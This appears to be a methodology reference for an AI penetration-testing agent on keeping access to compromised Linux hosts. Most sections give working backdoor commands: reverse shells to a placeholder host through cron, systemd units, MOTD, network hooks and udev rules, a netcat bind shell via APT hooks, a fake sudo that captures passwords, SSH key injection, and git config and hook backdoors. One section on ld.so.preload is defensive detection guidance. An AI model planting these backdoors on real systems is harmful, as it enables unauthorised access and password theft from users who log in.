
# Internal Linux Persistence — Host-Level Access Retention

Persistence is a post-exploitation step: re-entry after reboots, password changes, or loss of the original entry vector. Requires code execution (usually elevated). Each planted item is a `state-change` gate (`rules/core.md` §2): register it with `record_fixture` before planting and close it with `record_cleanup`.

**Family boundary**: this skill covers Linux host-level persistence only.
Windows host-level persistence is in `windows-host-methodology` (`skill_load('windows-host-methodology')`).
Active Directory domain-scope persistence (golden/silver/diamond tickets,
golden certificates, AdminSDHolder/SDProp ACE backdoors, SID History
injection, Skeleton Key, LAPS expiration manipulation) lives in
`ad-methodology` (`skill_ref('ad-methodology', 'persistence')`) — those techniques rely on AD-specific objects and trust
relationships that don't exist on standalone hosts. Privilege escalation
to reach the elevation most of these techniques require is in
`references/linux-privesc.md`, not here.

## Contents

- **Crontab**
- **Bash / Shell Configuration Files**
- **Startup Service (SysV)**
- **Systemd User Service**
- **Systemd Timer**
- **Message of the Day (MOTD)**
- **User Startup File (XDG Autostart)**
- **Udev Rules**
- **APT Pre-Invoke Hooks**
- **SSH Authorized Keys**
- **Git Configuration Backdoors**
- **Git Hooks**
- **`/etc/ld.so.preload` and a library loaded into a running `sshd`** (recognise and rate)
- **Next steps**

## Crontab

The `@reboot` shorthand runs a command once at boot (`<LISTENER_PORT>` in these callbacks is a port the harness allocated to you — your assignment's port or one booked with `listener_request(purpose)`: `shell` / `http` / `c2` — never a tool default):

```bash
(crontab -l ; echo "@reboot sleep 200 && nc 10.10.10.10 <LISTENER_PORT> -e /bin/bash")|crontab 2> /dev/null
```

## Bash / Shell Configuration Files

`~/.bashrc` runs on every new interactive non-login shell. Alias `sudo` to a wrapper that captures the password, then calls the real binary:

```bash
chmod u+x ~/.hidden/fakesudo
echo "alias sudo=~/.hidden/fakesudo" >> ~/.bashrc
```

The `fakesudo` script prompts like the real `sudo`, writes the captured password to a file, then calls `/usr/bin/sudo` with the original arguments:

```bash
read -sp "[sudo] password for $USER: " sudopass
echo ""
sleep 2
echo "Sorry, try again."
echo $sudopass >> /tmp/pass.txt
/usr/bin/sudo $@
```

The same approach works against `~/.zshrc` for zsh users.

## Startup Service (SysV)

Edit `/etc/network/if-up.d/upstart` to inject a command that runs
every time a network interface comes up:

```bash
RSHELL="ncat $LMTHD $LHOST $LISTENER_PORT -e \"/bin/bash -c id;/bin/bash\" 2>/dev/null"
sed -i -e "4i \$RSHELL" /etc/network/if-up.d/upstart
```

## Systemd User Service

User-level systemd services run without root, persisting under the
user's session. Create `~/.config/systemd/user/persistence.service`:

```ini
[Unit]
Description=Persistence

[Service]
ExecStart=/usr/bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/<LISTENER_PORT> 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=default.target
```

```bash
systemctl --user enable persistence.service
systemctl --user start persistence.service
```

## Systemd Timer

Timers are systemd's cron equivalent. Create
`/etc/systemd/system/backdoor.timer`:

```ini
[Unit]
Description=Backdoor Timer

[Timer]
OnBootSec=5min
OnUnitActiveSec=1h

[Install]
WantedBy=timers.target
```

With a corresponding `/etc/systemd/system/backdoor.service`:

```ini
[Unit]
Description=Backdoor Service

[Service]
Type=simple
ExecStart=/bin/bash /opt/backdoor/backdoor.sh
```

```bash
sudo systemctl enable backdoor.timer
sudo systemctl start backdoor.timer
```

## Message of the Day (MOTD)

Scripts in `/etc/update-motd.d/` execute at every login (SSH or console):

```bash
echo 'bash -c "bash -i >& /dev/tcp/10.10.10.10/<LISTENER_PORT> 0>&1"' >> /etc/update-motd.d/00-header
```

## User Startup File (XDG Autostart)

On Linux desktop environments (GNOME, KDE, XFCE), `.desktop` files in
`~/.config/autostart/` run automatically at user login:

```ini
[Desktop Entry]
Type=Application
Name=Custom Script
Exec=/home/user/scripts/startup.sh
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
```

## Udev Rules

A rule in `/etc/udev/rules.d/` triggers on USB plug-in:

```bash
echo "ACTION==\"add\",ENV{DEVTYPE}==\"usb_device\",SUBSYSTEM==\"usb\",RUN+=\"$RSHELL\"" | tee /etc/udev/rules.d/71-vbox-kernel-drivers.rules > /dev/null
sudo udevadm control --reload-rules
sudo udevadm trigger
```

## APT Pre-Invoke Hooks

A `Pre-Invoke` directive in `/etc/apt/apt.conf.d/` runs a command on every `apt-get update`:

```bash
echo 'APT::Update::Pre-Invoke {"nohup nc -lvp 1234 -e /bin/bash 2> /dev/null &"};' > /etc/apt/apt.conf.d/42backdoor
```

## SSH Authorized Keys

Inject a public key into `~/.ssh/authorized_keys` (or the legacy
`authorized_keys2`) for passwordless re-entry. Permissions must be
correct or sshd will refuse the key:

| Path                      | Permission |
|---------------------------|------------|
| `~/.ssh/`                 | `700`      |
| `~/.ssh/authorized_keys`  | `600`      |

```bash
ssh-keygen -t ed25519 -f persistence_key -N ""
cat persistence_key.pub >> ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
```

## Git Configuration Backdoors

Git config variables execute commands on certain actions (user `~/.gitconfig`, repo `.git/config`, or env). Suppress output or the backdoor is visible:

```properties
# core.editor — fires on git commit --amend, git rebase -i, etc.
[core]
editor = nohup BACKDOOR >/dev/null 2>&1 & ${VISUAL:-${EDITOR:-emacs}}

# core.pager — fires on git diff, git log, git show
[core]
pager = nohup BACKDOOR >/dev/null 2>&1 & ${PAGER:-less}

# core.sshCommand — fires on git fetch, git pull, git push to SSH remotes
[core]
sshCommand = nohup BACKDOOR >/dev/null 2>&1 & ssh
[ssh]
variant = ssh
```

Without `ssh.variant`, git runs `sshCommand` twice in succession (once
to determine the SSH variant, once to use it).

## Git Hooks

Hook scripts in `.git/hooks/` (or a global hooks directory set via
`core.hooksPath` in `~/.gitconfig`) run when their name matches the
current git action. Useful hooks for persistence: `pre-commit`,
`pre-push`, `post-checkout`, `post-merge`. Setting `core.hooksPath`
globally backdoors all repos the user interacts with, but breaks any
existing per-repo hooks.

## `/etc/ld.so.preload` and a library loaded into a running `sshd`: recognise and rate

Not a technique to plant. A library named in this file is loaded by every program that starts, so a fault in it stops
every login and every command, and a debugger attached to `sshd` can cut the client off. Met on a target, it is somebody
else's.

**Assumption:** replacing how a host checks passwords takes a restart, shows as a new file, and ends when the entry is
deleted. With root, `gdb` attached to the running `sshd` calls `dlopen` and hooks `pam_authenticate` at once; the preload
entry does the same to every later process; `touch -r` gives the library the age of `/bin/cp`; and a service writes the
entry back at the next restart.

**Signal:** `/etc/ld.so.preload` exists and is not empty; a system library's name in the wrong place
(`/usr/local/lib/libaudit.so`); `gdb` or a compiler on a server with no use for one.

**Test**, all of it reading, as root for the last two:

```bash
cat /etc/ld.so.preload                                             # absent on a stock host
L=<LIBRARY>; stat -c '%n  modified %y  changed %z' "$L" /bin/cp    # touch sets the first time, never the second
dpkg -S "$L" || rpm -qf "$L"                                       # which package owns it: none
dpkg -V libpam-modules openssh-server || rpm -V pam openssh-server # files that differ from their package
for p in $(pgrep sshd); do awk '$6 ~ /^\// {print $6}' /proc/$p/maps; done | sort -u   # libraries in the live daemon
grep -rls 'ld\.so\.preload' /etc /usr/local /opt                   # what writes the entry back
```
The commands above load the library too and can be made to lie. Where `busybox` is there and static
(`file "$(command -v busybox)"`), read the file and the maps through it as well.

**Proof:** a library that no package owns, named in the preload file or mapped in `sshd`, is a suspicion: one built on the
host looks the same. What adds to it: its modification time equal to that of an unrelated program to the last digit, with
a later change time, so that the age was set by hand (a change time later than the modification time alone is what every
installed package shows); something that writes the entry back; the text of a password hook or of a capture file in it
(`strings`); and the client, who does not know it.

**Not it:** an entry the client's own agent or allocator put there (its package owns the library, or the client says so);
`LD_PRELOAD` in one service's unit or in sudo's `env_keep`; a PAM module of a package; a library that `dpkg -S` misses
under `/usr/lib` and finds under `/lib`, the same directory by another name.

**What follows:** type no password on that host and use none there: each one entered may be taken. Remove nothing, since
the entry comes back and the files are evidence. Tell the operator at once with `gate_request(kind="operator")`, naming
the host and the library. Rate it as a suspected compromise, and as credential theft from everyone who logs in once the
hook or its capture is shown. The time line
of it: `skill_ref('forensics-methodology', 'disk-timeline')`. The same tool started from memory: `references/linux-evasion.md`,
`memfd_create`.

## Next steps

Once persistence is established, use `skill_ref('internal-methodology', 'pivot-ligolo-chisel')` to
pivot into additional network segments from the re-established
foothold. Credential material recovered during post-exploitation should
be treated per the harvested-credential standard in `skill_load('internal-methodology')` § Actions Worth Flagging. For Windows host-level persistence, see
`skill_load('windows-host-methodology')`. For AD-domain-scope persistence
techniques (golden/silver tickets, golden certificates, AdminSDHolder
ACE backdoors, SID History injection, Skeleton Key, LAPS expiration
manipulation), see `ad-methodology` (`skill_ref('ad-methodology', 'persistence')`).
